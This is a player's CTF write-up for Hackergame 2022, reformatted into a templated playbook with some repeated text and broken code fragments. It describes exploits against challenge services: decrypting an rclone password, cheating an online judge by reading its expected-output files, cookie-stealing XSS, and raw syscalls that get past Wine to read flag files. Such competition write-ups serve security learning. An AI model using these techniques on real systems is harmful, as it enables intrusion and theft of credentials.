# Hackergame 2022 部分 WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34B9FECE011E187E`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/Mufanc/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Mufanc/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

&emsp;&emsp;今年的签到题比 Hackergame 2021 简单了不少，直接改 URL 后面的 result 为 2022 即可：

## Concept

&emsp;&emsp;今年的签到题比 Hackergame 2021 简单了不少，直接改 URL 后面的 result 为 2022 即可：

## Objective

Reproduce the documented solution for Hackergame 2022 部分 WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到
- VSCode 里的 flag
- Rclone 里的 flag
- HeiLang

## Tools

netcat, python, strings, file

## Phases

### analysis: 签到

&emsp;&emsp;今年的签到题比 Hackergame 2021 简单了不少，直接改 URL 后面的 result 为 2022 即可：

**Expected:** http://{target_ip}:12022/?result=2022

### flag_recovery: VSCode 里的 flag

&emsp;&emsp;解压完直接 grep flag：

```bash
grep -r -E 'flag\{.*\}' user
```

### flag_recovery: Rclone 里的 flag

&emsp;&emsp;注意到有一个 rclone.conf 文件，我们可以把 pass 解密： 参考 Get Password and Salt From Config 和 How to retrieve a ‘crypt’ password from a config file

**Expected:** [flag2]
type = ftp
host = ftp.example.com
user = user
pass = tqqTq4tmQRDZ0sT_leJr7-WtCiHVXSMrVN49dWELPH1uce-5DPiuDtjBUN3EI38zvewgN5JaZqAirNnLlsQ

### analysis: HeiLang

&emsp;&emsp;做几次正则替换，把代码变成这样即可：

```python
import numpy as np

a = np.zeros((10000,), dtype=int)

a[np.array([1225, 2381, 2956, 3380, 3441, 4073, 4090, 4439, 5883, 6253, 7683, 8231, 9933])] = 978
a[np.array([412, 5923, 7217, 7289, 7336, 9991, 9995])] = 51
```

### analysis: Xcaptcha

&emsp;&emsp;用 Python 模拟请求，实现快速计算：

```python
import re

import httpx

token = <REDACTED_SECRET>'

client = httpx.Client(follow_redirects=True)

client.get(
    'http://{target_ip}:10047/xcaptcha', params={
        'token': token
    }
)

resp = client.get('http://{target_ip}:10047/xcaptcha')
result = [eval(it) for it in re.findall(r'([+\d]+) 的结果是？', resp.text)]

payload = dict(zip([f'captcha{it}' for it in (1, 2, 3)], result))

resp = client.post(
    'http://{target_ip}:10047/xcaptcha', data=payload
)

print(resp.text)
```

### analysis: 猜数字

&emsp;&emsp;一开始被题目给绕进去了，以为是要玩随机种子碰撞，后来仔细研究了判断代码，这里摘录一段： &emsp;&emsp;即不大于也不小于……除了等于之外，还有 NaN 嘛！提交 NaN 即可；如果不想用 Python 模拟请求，也可以在网页打断点，请求发送之前改掉数据

```java
var guess = Double.parseDouble(event.asCharacters().getData());

var isLess = guess  this.number + 1e-6 / 2;

var isPassed = !isLess && !isMore;
```

### analysis: 特殊字符混入

&emsp;&emsp;自己做了一天也没做出来…… 果然这玩意还得是看 前人的智慧

Documented artifact:
\catcode `\#=12
\catcode `\_=12
\<REDACTED_FLAG>

### analysis: 无法 AC 的题目

&emsp;&emsp;十分简单，直接读评测数据并输出就行了：

```c
#include 

int main() {
    FILE *fp = fopen("/proc/self/cwd/data/static.out", "r");

    char buffer[4096];
    while (fscanf(fp, "%s", buffer) != EOF) {
        printf("%s\n", buffer);
    }

    return 0;
}
```

### analysis: 动态数据

&emsp;&emsp;参考 How to Embed Binary Data in Program Code 的实现，用内联汇编将 .out 文件包含进程序中，同时用共享内存计数，判断是第几组数据：

```c
#include 
#include 

#define IMPORT(path, name)                                        \
    __asm__(                                                      \
        ".section .rodata\n\t"                                    \
        ".global " #name "_addr\n\t"                              \
        ".balign 16\n"                                            \
        #name "_addr:\n\t"                                        \
        ".incbin " #path "\n\t"                                   \
        ".byte 0\n\t"                                             \
    );                                                            \
    extern const __attribute__((aligned(16))) void *name##_addr;

IMPORT("data/dynamic0.out", dynamic0);
IMPORT("data/dynamic1.out", dynamic1);
IMPORT("data/dynamic2.out", dynamic2);
IMPORT("data/dynamic3.out", dynamic3);
IMPORT("data/dynamic4.out", dynamic4);

int main() {
    int id = shmget(114514, 0x1000, IPC_CREAT | 0666);
    char *addr = (char *) shmat(id, NULL, 0);

    if (addr[0] == 0) {
        FILE *fp = fopen("/proc/self/cwd/data/static.out", "r");

        char buffer[4096];
        while (fscanf(fp, "%s", buffer) != EOF) {
            printf("%s\n", buffer);
        }
    } else {
        switch (addr[0]) {
            case 1: {
                printf("%s", (char *) &dynamic0_addr);
                break;
            }
            case 2: {
                printf("%s", (char *) &dynamic1_addr);
                break;
            }
            case 3: {
                printf("%s", (char *) &dynamic2_addr);
                break;
            }
            case 4: {
                printf("%s", (char *) &dynamic3_addr);
                break;
            }
            case 5: {
                printf("%s", (char *) &dynamic4_addr);
                break;
            }
        }
    }

    addr[0] += 1;

    return 0;
}
```

### analysis: 微积分计算小练习

&emsp;&emsp;「姓名」一栏的内容会被直接字符串拼接进最终的网页，结合 bot.py，可以考虑注入一段脚本，在姓名加载后，将分数一栏替换成 document.cookie：

Documented artifact:

### analysis: 杯窗鹅影

&emsp;&emsp;Wine 似乎没有什么很好的手段拦截直接进行的系统调用，基于此，我们可以把 syscall 以内联汇编的形式写进可执行文件，两个问都可以通过： Flag 1 Flag 2 &emsp;&emsp;以及为什么拿到这两个 Flag 的人数会相差这么多，难道还有什么别的解法么🤔

```c
#include 
int main() {
    int tmp;
    const char buffer[256] = {'/', 'f', 'l', 'a', 'g', '1', '\0'};

    __asm__ __volatile__ (
        "syscall"
        : "=a"(tmp)
        : "0"(2 /* SYS_open */), "D"(buffer), "S"(0 /* O_RDONLY */)
        : "memory"
    );

    __asm__ __volatile__ (
        "syscall"
        : "=a"(tmp)
        : "0"(0 /* SYS_read */), "D"(tmp), "S"(buffer), "d"(sizeof(buffer))
        : "memory"
    );

    printf("%s\n", buffer);

    return 0;
}
```

### analysis: 杯窗鹅影 (command 2)

&emsp;&emsp;Wine 似乎没有什么很好的手段拦截直接进行的系统调用，基于此，我们可以把 syscall 以内联汇编的形式写进可执行文件，两个问都可以通过： Flag 1 Flag 2 &emsp;&emsp;以及为什么拿到这两个 Flag 的人数会相差这么多，难道还有什么别的解法么🤔

```c
#include 

int main() {
    int tmp;
    const char buffer[256] = {'/', 'r', 'e', 'a', 'd', 'f', 'l', 'a', 'g', '\0'};

    __asm__ __volatile__ (
        "syscall"
        : "=a"(tmp)
        : "0"(59 /* SYS_execve */), "D"(buffer), "S"(0), "d"(0)
        : "memory"
    );

    printf("%s\n", buffer);

    return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/Mufanc/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Mufanc/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
